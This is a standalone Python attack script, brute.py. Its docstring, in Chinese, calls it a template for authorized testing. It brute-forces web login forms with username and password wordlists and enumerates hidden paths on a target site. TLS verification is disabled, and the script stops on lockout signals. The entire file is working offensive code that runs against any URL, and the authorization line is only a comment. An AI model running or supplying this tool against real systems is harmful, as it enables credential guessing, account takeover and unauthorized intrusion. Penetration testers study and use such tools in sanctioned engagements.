#!/usr/bin/env python3
"""
brute.py login -u URL --field user --field-pass pass --users users.txt --pass passwords.txt
          [--success-status 302] [--success-re "dashboard|home"] [--rate 5]
brute.py path  -u BASE_URL --wordlist dirs.txt [--ext php,html] [--rate 10]
          [--notfound-len 1234] [--method GET] [-H "K: V"...] [--out OUTDIR]

参考模板 —— 非通用成品。执行前复制到 OUTDIR 并按目标改：字段名、判定规则、字典。
stdlib only；TLS 校验默认关闭。带速率限制与锁定检测；检测到锁定立即停止。
输出 JSON 摘要 + OUTDIR/report.json。仅对授权测试目标使用。
"""
import argparse, json, os, ssl, sys, time, urllib.error, urllib.parse, urllib.request

CTX = ssl.create_default_context(); CTX.check_hostname = False; CTX.verify_mode = ssl.CERT_NONE
UA = "Mozilla/5.0 (brute-force)"

class Limiter:
    def __init__(self, rate):
        self.min_gap = 1.0 / max(rate, 0.1)
        self.last = 0.0
    def wait(self):
        gap = time.time() - self.last
        if gap < self.min_gap:
            time.sleep(self.min_gap - gap)
        self.last = time.time()

def send(url, method, headers, body, timeout, limiter):
    limiter.wait()
    data = body.encode() if body is not None else None
    req = urllib.request.Request(url, data=data if method != "GET" else None, method=method)
    req.add_header("User-Agent", UA)
    for k, v in headers.items():
        req.add_header(k, v)
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, context=CTX, timeout=timeout) as r:
            b = r.read()
            return {"status": r.status, "len": len(b), "ms": int((time.time()-t0)*1000),
                    "body": b.decode("utf-8", "ignore")[:2000],
                    "loc": r.headers.get("Location", ""), "setc": r.headers.get("Set-Cookie", "")}
    except urllib.error.HTTPError as e:
        b = e.read()
        return {"status": e.code, "len": len(b), "ms": int((time.time()-t0)*1000),
                "body": b.decode("utf-8", "ignore")[:2000],
                "loc": e.headers.get("Location", ""), "setc": e.headers.get("Set-Cookie", "")}
    except Exception as e:
        return {"status": 0, "len": 0, "ms": int((time.time()-t0)*1000), "body": "",
                "loc": "", "setc": "", "err": str(e)}

LOCK_STATUS = {403, 429, 423}

def is_lock(r, base_ms):
    if r["status"] in LOCK_STATUS:
        return True
    return r["ms"] > base_ms * 5 + 2000

def mode_login(args, headers, limiter):
    users = open(args.users, encoding="utf-8").read().split()
    pwds = [l.rstrip("\n") for l in open(args.passwd, encoding="utf-8") if l.strip()]
    if args.data:
        base_body = args.data.replace("{USER}", "probe").replace("{PASS}", "probe")
    else:
        base_body = urllib.parse.urlencode({args.field: "probe", args.field_pass: "probe"})
    hb = dict(headers); hb.setdefault("Content-Type", "application/x-www-form-urlencoded")
    base = send(args.url, "POST", hb, base_body, args.timeout, limiter)
    base_ms = base.get("ms", 200) or 200
    hits, fails, events = [], [], []
    for u in users:
        for p in pwds:
            if args.data:
                body = args.data.replace("{USER}", urllib.parse.quote(u)).replace("{PASS}", urllib.parse.quote(p))
            else:
                body = urllib.parse.urlencode({args.field: u, args.field_pass: p})
            r = send(args.url, "POST", hb, body, args.timeout, limiter)
            ok = (r["status"] in args.success_status) or (args.success_re and args.success_re in r["body"]) or (args.success_re and args.success_re in r["loc"])
            if ok:
                hits.append({"user": u, "pass": p, "status": r["status"], "loc": r["loc"]})
                print("HIT", u, p, r["status"])
                return {"mode": "login", "hits": hits, "fails": fails, "events": events,
                        "note": "hit - stopped"}
            else:
                fails.append({"user": u, "pass": p, "status": r["status"], "len": r["len"]})
            if is_lock(r, base_ms):
                events.append({"at": u + ":" + p, "status": r["status"], "ms": r["ms"]})
                print("LOCK-SIGNAL", u, p, r["status"], str(r["ms"]) + "ms - stopping")
                return {"mode": "login", "hits": hits, "fails": fails, "events": events,
                        "note": "lock signal - stopped"}
    return {"mode": "login", "hits": hits, "fails": fails, "events": events, "note": "exhausted"}

def mode_path(args, headers, limiter):
    words = [l.strip().lstrip("/") for l in open(args.wordlist, encoding="utf-8") if l.strip()]
    exts = [e if e.startswith(".") else "." + e for e in args.ext.split(",")] if args.ext else [""]
    probe = send(args.url.rstrip("/") + "/" + "zz-not-exist-zz9x", "GET", headers, None, args.timeout, limiter)
    nf_status, nf_len = probe["status"], probe["len"]
    print("404 baseline:", nf_status, nf_len)
    hits = []
    for w in words:
        for e in exts:
            url = args.url.rstrip("/") + "/" + w + e
            r = send(url, "GET", headers, None, args.timeout, limiter)
            exists = r["status"] != nf_status or (r["status"] == nf_status and r["len"] != nf_len and r["len"] > 0)
            if exists and r["status"] not in (0,):
                hits.append({"path": "/" + w + e, "status": r["status"], "len": r["len"]})
                print("FOUND", "/" + w + e, r["status"], r["len"])
            if is_lock(r, 200):
                print("LOCK-SIGNAL - stopping")
                return {"mode": "path", "baseline": {"status": nf_status, "len": nf_len},
                        "hits": hits, "note": "lock signal - stopped"}
    return {"mode": "path", "baseline": {"status": nf_status, "len": nf_len}, "hits": hits,
            "note": "exhausted"}

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", choices=["login", "path"])
    ap.add_argument("-u", "--url", required=True)
    ap.add_argument("--method", default="GET")
    ap.add_argument("--field", help="login username field")
    ap.add_argument("--field-pass", help="login password field")
    ap.add_argument("-d", "--data", help='login body template, e.g. "u={USER}&p={PASS}"')
    ap.add_argument("--users")
    ap.add_argument("--pass", dest="passwd")
    ap.add_argument("--wordlist")
    ap.add_argument("--ext", help="comma extensions for path mode")
    ap.add_argument("--success-status", default="200,302,301")
    ap.add_argument("--success-re", default="")
    ap.add_argument("--rate", type=float, default=None)
    ap.add_argument("--timeout", type=int, default=15)
    ap.add_argument("-H", action="append", default=[])
    ap.add_argument("--out", default="brute-out")
    args = ap.parse_args()
    if args.mode == "login" and not (args.users and args.passwd and args.field and args.field_pass):
        raise SystemExit("login mode needs --users --pass --field --field-pass")
    if args.mode == "path" and not args.wordlist:
        raise SystemExit("path mode needs --wordlist")
    if args.rate is None:
        args.rate = 5.0 if args.mode == "login" else 10.0
    headers = {}
    for h in args.H:
        k, _, v = h.partition(":")
        headers[k.strip()] = v.strip()
    args.success_status = {int(x) for x in args.success_status.split(",") if x.strip()}
    limiter = Limiter(args.rate)
    rep = mode_login(args, headers, limiter) if args.mode == "login" else mode_path(args, headers, limiter)
    os.makedirs(args.out, exist_ok=True)
    path = os.path.join(args.out, "report.json")
    with open(path, "w", encoding="utf-8") as f:
        json.dump(rep, f, ensure_ascii=False, indent=2)
    print("note:", rep["note"], "hits:", len(rep["hits"]), "report:", path)

if __name__ == "__main__":
    main()